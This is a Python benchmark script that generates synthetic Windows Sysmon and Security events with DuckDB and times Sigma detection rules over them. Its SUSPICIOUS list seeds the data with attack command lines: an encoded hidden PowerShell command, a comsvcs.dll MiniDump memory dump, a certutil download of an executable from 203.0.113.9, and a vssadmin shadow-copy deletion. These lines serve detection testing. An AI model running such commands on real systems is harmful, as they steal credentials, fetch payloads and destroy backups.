"""Benchmark: synthetic Sysmon/Security events in Parquet, SigmaHQ rules, DuckDB.

    python benchmarks/bench.py --events 10000000 --rules .sigmahq/rules/windows

1. Generates N events with DuckDB (deterministic: hash-based pseudo-random choices
   from small vocabularies of realistic values, plus a small share of suspicious
   command lines), written to benchmarks/data/events_<N>.parquet (zstd).
2. Compiles the rules against the file's schema with the built-in windows mapping.
3. Times `hunt` in batch mode (many rules per scan) over all runnable rules, with
   and without pre-filtering by log source (runs alternate; best of --repeat), and
   batch vs per-rule mode over a fixed subset.

Numbers depend heavily on hardware, thread count and data shape; the script prints
the machine it ran on. Match counts are meaningless (synthetic data).
"""

from __future__ import annotations

import argparse
import os
import platform
import subprocess
import time
from pathlib import Path

import duckdb

from sigmaduck import load_mapping
from sigmaduck.engine import Dataset, compile_for_dataset, hunt, load_rules

HERE = Path(__file__).resolve().parent

IMAGES = [
    "C:\\Windows\\System32\\svchost.exe",
    "C:\\Windows\\System32\\cmd.exe",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    "C:\\Windows\\explorer.exe",
    "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
    "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
    "C:\\Windows\\System32\\rundll32.exe",
    "C:\\Windows\\System32\\conhost.exe",
    "C:\\Windows\\System32\\taskhostw.exe",
    "C:\\Windows\\System32\\certutil.exe",
    "C:\\Windows\\System32\\reg.exe",
    "C:\\Users\\Public\\updater.exe",
]
CMDS = [
    "svchost.exe -k netsvcs -p -s Schedule",
    "cmd.exe /c dir C:\\Users",
    "powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\Scripts\\inventory.ps1",
    "explorer.exe",
    '"chrome.exe" --type=renderer --lang=en-US',
    '"WINWORD.EXE" /n "C:\\Users\\bob\\Documents\\report.docx"',
    "rundll32.exe shell32.dll,Control_RunDLL",
    "conhost.exe 0xffffffff -ForceV1",
    "taskhostw.exe",
    "certutil.exe -verify C:\\certs\\root.cer",
    "reg.exe query HKLM\\Software\\Microsoft\\Windows\\CurrentVersion",
    "updater.exe /silent",
]
SUSPICIOUS = [
    "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
    "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Users\\Public\\l.dmp full",
    "certutil.exe -urlcache -split -f http://203.0.113.9/a.exe C:\\Users\\Public\\a.exe",
    "vssadmin.exe delete shadows /all /quiet",
    "wmic.exe process call create calc.exe",
]
USERS = ["CORP\\alice", "CORP\\bob", "NT AUTHORITY\\SYSTEM", "CORP\\adm-carol", "NT AUTHORITY\\NETWORK SERVICE"]
IPS = ["10.0.4.17", "10.0.9.250", "172.16.3.4", "192.168.1.20", "203.0.113.50", "8.8.8.8", "fe80::1", "2606:4700::1111"]
KEYS = [
    "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDrive",
    "HKU\\S-1-5-21-1\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
    "HKLM\\SYSTEM\\CurrentControlSet\\Services\\bam\\State\\UserSettings",
]
DETAILS = ["C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe /background", "C:\\Users\\bob\\AppData\\Roaming\\upd\\updater.exe", "DWORD (0x00000001)"]


def _pick(values: list[str], salt: str) -> str:
    arr = "[" + ", ".join("'" + v.replace("'", "''") + "'" for v in values) + "]"
    return f"{arr}[1 + (hash(i, '{salt}') % {len(values)})::INTEGER]"


def generate(path: Path, n: int) -> None:
    con = duckdb.connect()
    sysmon = "Microsoft-Windows-Sysmon/Operational"
    con.execute(
        f"""
        COPY (
          SELECT
            i AS RecordId,
            TIMESTAMP '2026-11-01' + to_microseconds(i * 1000) AS UtcTime,
            CASE WHEN hash(i, 'ch') % 10 = 0 THEN 'Security' ELSE '{sysmon}' END AS Channel,
            CASE WHEN hash(i, 'ch') % 10 = 0 THEN 4688
                 ELSE [1, 1, 1, 1, 3, 3, 7, 11, 13, 22][1 + (hash(i, 'eid') % 10)::INTEGER] END AS EventID,
            'WS-' || lpad(((hash(i, 'host') % 500))::VARCHAR, 4, '0') AS Computer,
            {_pick(IMAGES, "img")} AS Image,
            CASE WHEN hash(i, 'sus') % 1000 = 0 THEN {_pick(SUSPICIOUS, "s2")} ELSE {_pick(CMDS, "cmd")} END AS CommandLine,
            {_pick(IMAGES, "pimg")} AS ParentImage,
            {_pick(USERS, "usr")} AS User,
            {_pick(IPS, "dip")} AS DestinationIp,
            (hash(i, 'port') % 65535)::INTEGER AS DestinationPort,
            {_pick(KEYS, "key")} AS TargetObject,
            {_pick(DETAILS, "det")} AS Details,
            {_pick(IMAGES, "nimg")} AS NewProcessName
          FROM range({n}) t(i)
        ) TO '{path}' (FORMAT parquet, COMPRESSION zstd)
        """
    )


def machine() -> str:
    cpu = platform.processor() or platform.machine()
    if platform.system() == "Darwin":
        try:
            cpu = subprocess.run(["sysctl", "-n", "machdep.cpu.brand_string"], capture_output=True, text=True, check=True).stdout.strip()
            mem = int(subprocess.run(["sysctl", "-n", "hw.memsize"], capture_output=True, text=True, check=True).stdout) / 2**30
            cpu += f", {mem:.0f} GiB RAM"
        except (OSError, subprocess.CalledProcessError):
            pass
    return f"{cpu}, {os.cpu_count()} logical CPUs, {platform.system()} {platform.release()}, Python {platform.python_version()}, DuckDB {duckdb.__version__}"


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--events", type=int, default=10_000_000)
    ap.add_argument("--rules", action="append", required=True, help="rule directory (repeatable)")
    ap.add_argument("--subset", type=int, default=50, help="rules used for the batch vs per-rule comparison")
    ap.add_argument("--batch-size", type=int, default=10)
    ap.add_argument("--repeat", type=int, default=3, help="take the best of this many runs")
    ns = ap.parse_args()

    data = HERE / "data" / f"events_{ns.events}.parquet"
    data.parent.mkdir(exist_ok=True)
    if not data.exists():
        t = time.perf_counter()
        generate(data, ns.events)
        print(f"generated {ns.events:,} events in {time.perf_counter() - t:.1f}s -> {data} ({data.stat().st_size / 2**20:.0f} MiB)")

    mapping = load_mapping("windows")
    rules, failures = load_rules(ns.rules)
    ds = Dataset([str(data)])
    t = time.perf_counter()
    compiled, _ = compile_for_dataset(rules, ds, mapping)
    compile_s = time.perf_counter() - t
    runnable = [c.rule for c in compiled]
    print(f"machine: {machine()}")
    print(f"rules: {len(rules)} loaded ({len(failures)} unparseable), {len(runnable)} runnable on this schema, compile {compile_s:.2f}s")

    def best(fn: object, repeat: int) -> tuple[float, int]:
        times, matches = [], 0
        for _ in range(repeat):
            res = fn()  # type: ignore[operator]
            times.append(res.elapsed_s)
            matches = res.total_matches
        return min(times), matches

    n = ns.events
    times: dict[bool, list[float]] = {True: [], False: []}
    found: dict[bool, int] = {}
    for _ in range(ns.repeat):
        for prefilter in (False, True):
            res = hunt(ds, runnable, mapping, mode="batch", batch_size=ns.batch_size, prefilter=prefilter)
            times[prefilter].append(res.elapsed_s)
            found[prefilter] = res.total_matches
    for prefilter in (False, True):
        el, m = min(times[prefilter]), found[prefilter]
        label = "pre-filtered by log source" if prefilter else "no pre-filter"
        print(
            f"| batch, all runnable rules, {label} | {len(runnable)} | {el:.2f} s | {len(runnable) / el:,.1f} rules/s | {len(runnable) * n / el / 1e6:,.1f} M rule-event evaluations/s | {m:,} matches |"
        )
    assert found[True] == found[False], "pre-filtered and unfiltered batch mode disagree"

    subset = runnable[: ns.subset]
    el_b, m_b = best(lambda: hunt(ds, subset, mapping, mode="batch", batch_size=ns.batch_size), ns.repeat)
    print(
        f"| batch, first {len(subset)} rules | {len(subset)} | {el_b:.2f} s | {len(subset) / el_b:,.0f} rules/s | {len(subset) * n / el_b / 1e6:,.1f} M rule-event evaluations/s | {m_b:,} matches |"
    )
    el_p, m_p = best(lambda: hunt(ds, subset, mapping, mode="per-rule"), 1)
    print(
        f"| per-rule, first {len(subset)} rules | {len(subset)} | {el_p:.2f} s | {len(subset) / el_p:,.1f} rules/s | {len(subset) * n / el_p / 1e6:,.1f} M rule-event evaluations/s | {m_p:,} matches |"
    )
    assert m_b == m_p, "batch and per-rule disagree"


if __name__ == "__main__":
    main()
